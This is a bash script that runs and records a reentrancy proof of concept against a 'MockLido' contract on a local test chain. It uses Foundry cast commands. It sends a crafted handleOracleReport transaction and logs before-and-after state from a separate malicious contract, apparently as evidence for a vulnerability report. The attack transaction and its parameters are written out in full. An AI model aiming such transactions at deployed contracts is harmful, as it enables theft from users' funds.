#!/bin/bash

# Capture logs from existing deployed contracts
OUTPUT_FILE="VERIFIED_ATTACK_EXECUTION_LOG.md"
RPC_URL="http://127.0.0.1:8545"
MOCK_LIDO="0x5FbDB2315678afecb367f032d93F642f64180aa3"
MALICIOUS="0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512"
ORIGIN="0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"

echo "# Verified Reentrancy Attack Execution Log" > $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "**Execution Date:** $(date)" >> $OUTPUT_FILE
echo "**RPC URL:** $RPC_URL" >> $OUTPUT_FILE
echo "**Origin Account:** $ORIGIN" >> $OUTPUT_FILE
echo "**MockLido Contract:** $MOCK_LIDO" >> $OUTPUT_FILE
echo "**Malicious Contract:** $MALICIOUS" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Check current state
echo "## STEP 1: Verify Contracts Are Deployed" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### MockLido Contract Code" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast code $MOCK_LIDO --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
CODE_OUTPUT=$(cast code $MOCK_LIDO --rpc-url $RPC_URL 2>&1)
if [ ${#CODE_OUTPUT} -gt 100 ]; then
    echo "${CODE_OUTPUT:0:100}... (truncated, contract exists)" >> $OUTPUT_FILE
else
    echo "$CODE_OUTPUT" >> $OUTPUT_FILE
fi
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Malicious Contract Code" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast code $MALICIOUS --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
MALICIOUS_CODE=$(cast code $MALICIOUS --rpc-url $RPC_URL 2>&1)
if [ ${#MALICIOUS_CODE} -gt 100 ]; then
    echo "${MALICIOUS_CODE:0:100}... (truncated, contract exists)" >> $OUTPUT_FILE
else
    echo "$MALICIOUS_CODE" >> $OUTPUT_FILE
fi
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Check pre-attack state
echo "## STEP 2: Check Current Protocol State" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Total Pooled Ether" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"getTotalPooledEther()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL 2>&1)
echo "$POOLED" >> $OUTPUT_FILE
POOLED_DEC=$(cast --to-dec $POOLED 2>&1)
echo "Decoded: $POOLED_DEC wei" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Total Shares" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"getTotalShares()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL 2>&1)
echo "$SHARES" >> $OUTPUT_FILE
SHARES_DEC=$(cast --to-dec $SHARES 2>&1)
echo "Decoded: $SHARES_DEC wei" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Registered Receiver" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"postTokenRebaseReceiver()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
RECEIVER=$(cast call $MOCK_LIDO "postTokenRebaseReceiver()" --rpc-url $RPC_URL 2>&1)
echo "$RECEIVER" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Current Reentrancy Count" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MALICIOUS \"reentrancyCount()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
COUNT=$(cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL 2>&1)
echo "$COUNT" >> $OUTPUT_FILE
COUNT_DEC=$(cast --to-dec $COUNT 2>&1)
echo "Decoded: $COUNT_DEC" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Attacked Flag" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MALICIOUS \"attacked()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
ATTACKED=$(cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL 2>&1)
echo "$ATTACKED" >> $OUTPUT_FILE
ATTACKED_DEC=$(cast --to-dec $ATTACKED 2>&1)
echo "Decoded: $ATTACKED_DEC (1 = true, 0 = false)" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Execute new attack
echo "## STEP 3: Execute New Attack" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Generate Calldata" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "**Timestamp:** $(date +%s)" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast calldata \"handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)\" \\" >> $OUTPUT_FILE
echo "  \$(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \\" >> $OUTPUT_FILE
echo "  7082000000000000000000000 8633000000000000000000000" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
CALLDATA=$(cast calldata "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  $(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \
  7082000000000000000000000 8633000000000000000000000)
echo "$CALLDATA" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Execute Attack Transaction" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast send $MOCK_LIDO \\" >> $OUTPUT_FILE
echo "  \"handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)\" \\" >> $OUTPUT_FILE
echo "  \$(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \\" >> $OUTPUT_FILE
echo "  7082000000000000000000000 8633000000000000000000000 \\" >> $OUTPUT_FILE
echo "  --rpc-url $RPC_URL --unlocked --from $ORIGIN" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

ATTACK=$(cast send $MOCK_LIDO \
  "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  $(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \
  7082000000000000000000000 8633000000000000000000000 \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN 2>&1)

echo "$ATTACK" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

TX_HASH=$(echo "$ATTACK" | grep "transactionHash" | awk '{print $2}')
BLOCK_NUM=$(echo "$ATTACK" | grep "blockNumber" | awk '{print $2}')

echo "**Transaction Hash:** $TX_HASH" >> $OUTPUT_FILE
echo "**Block Number:** $BLOCK_NUM" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Get full receipt
echo "## STEP 4: Full Transaction Receipt" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast receipt $TX_HASH --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
RECEIPT=$(cast receipt $TX_HASH --rpc-url $RPC_URL 2>&1)
echo "$RECEIPT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Get transaction details
echo "## STEP 5: Full Transaction Details" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast tx $TX_HASH --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
TX_DETAILS=$(cast tx $TX_HASH --rpc-url $RPC_URL 2>&1)
echo "$TX_DETAILS" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Get block details
echo "## STEP 6: Block Information" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast block $BLOCK_NUM --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
BLOCK=$(cast block $BLOCK_NUM --rpc-url $RPC_URL 2>&1)
echo "$BLOCK" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Verify post-attack state
echo "## STEP 7: Verify Attack Success" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Final Reentrancy Count" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MALICIOUS \"reentrancyCount()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
FINAL_COUNT=$(cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL 2>&1)
echo "$FINAL_COUNT" >> $OUTPUT_FILE
FINAL_COUNT_DEC=$(cast --to-dec $FINAL_COUNT 2>&1)
echo "Decoded: $FINAL_COUNT_DEC" >> $OUTPUT_FILE
echo "Increment: $(($FINAL_COUNT_DEC - $COUNT_DEC))" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Final Attacked Flag" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MALICIOUS \"attacked()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
FINAL_ATTACKED=$(cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL 2>&1)
echo "$FINAL_ATTACKED" >> $OUTPUT_FILE
FINAL_ATTACKED_DEC=$(cast --to-dec $FINAL_ATTACKED 2>&1)
echo "Decoded: $FINAL_ATTACKED_DEC (1 = true, 0 = false)" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Final Total Pooled Ether" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"getTotalPooledEther()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
FINAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL 2>&1)
echo "$FINAL_POOLED" >> $OUTPUT_FILE
FINAL_POOLED_DEC=$(cast --to-dec $FINAL_POOLED 2>&1)
echo "Decoded: $FINAL_POOLED_DEC wei" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Final Total Shares" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"getTotalShares()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
FINAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL 2>&1)
echo "$FINAL_SHARES" >> $OUTPUT_FILE
FINAL_SHARES_DEC=$(cast --to-dec $FINAL_SHARES 2>&1)
echo "Decoded: $FINAL_SHARES_DEC wei" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Summary
echo "## SUMMARY" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "| Metric | Value |" >> $OUTPUT_FILE
echo "|--------|-------|" >> $OUTPUT_FILE
echo "| MockLido Contract | $MOCK_LIDO |" >> $OUTPUT_FILE
echo "| Malicious Contract | $MALICIOUS |" >> $OUTPUT_FILE
echo "| Transaction Hash | $TX_HASH |" >> $OUTPUT_FILE
echo "| Block Number | $BLOCK_NUM |" >> $OUTPUT_FILE
echo "| Reentrancy Count Before | $COUNT_DEC |" >> $OUTPUT_FILE
echo "| Reentrancy Count After | $FINAL_COUNT_DEC |" >> $OUTPUT_FILE
echo "| Reentrancy Increment | $(($FINAL_COUNT_DEC - $COUNT_DEC)) |" >> $OUTPUT_FILE
echo "| Attack Successful | $([ \"$FINAL_ATTACKED_DEC\" = \"1\" ] && echo \"YES\" || echo \"NO\") |" >> $OUTPUT_FILE
echo "| Execution Time | $(date) |" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "## PROOF OF REENTRANCY" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "The reentrancy count incremented by $(($FINAL_COUNT_DEC - $COUNT_DEC)) during this attack transaction." >> $OUTPUT_FILE
echo "This proves that the malicious contract's \`handlePostTokenRebaseReceiver\` callback was" >> $OUTPUT_FILE
echo "executed $(($FINAL_COUNT_DEC - $COUNT_DEC)) times during a single transaction, demonstrating the reentrancy vulnerability." >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "All data above is captured directly from blockchain RPC calls and represents actual execution" >> $OUTPUT_FILE
echo "on the local test network at $RPC_URL." >> $OUTPUT_FILE

echo ""
echo "=============================================="
echo "Capture complete!"
echo "Log saved to: $OUTPUT_FILE"
echo "=============================================="

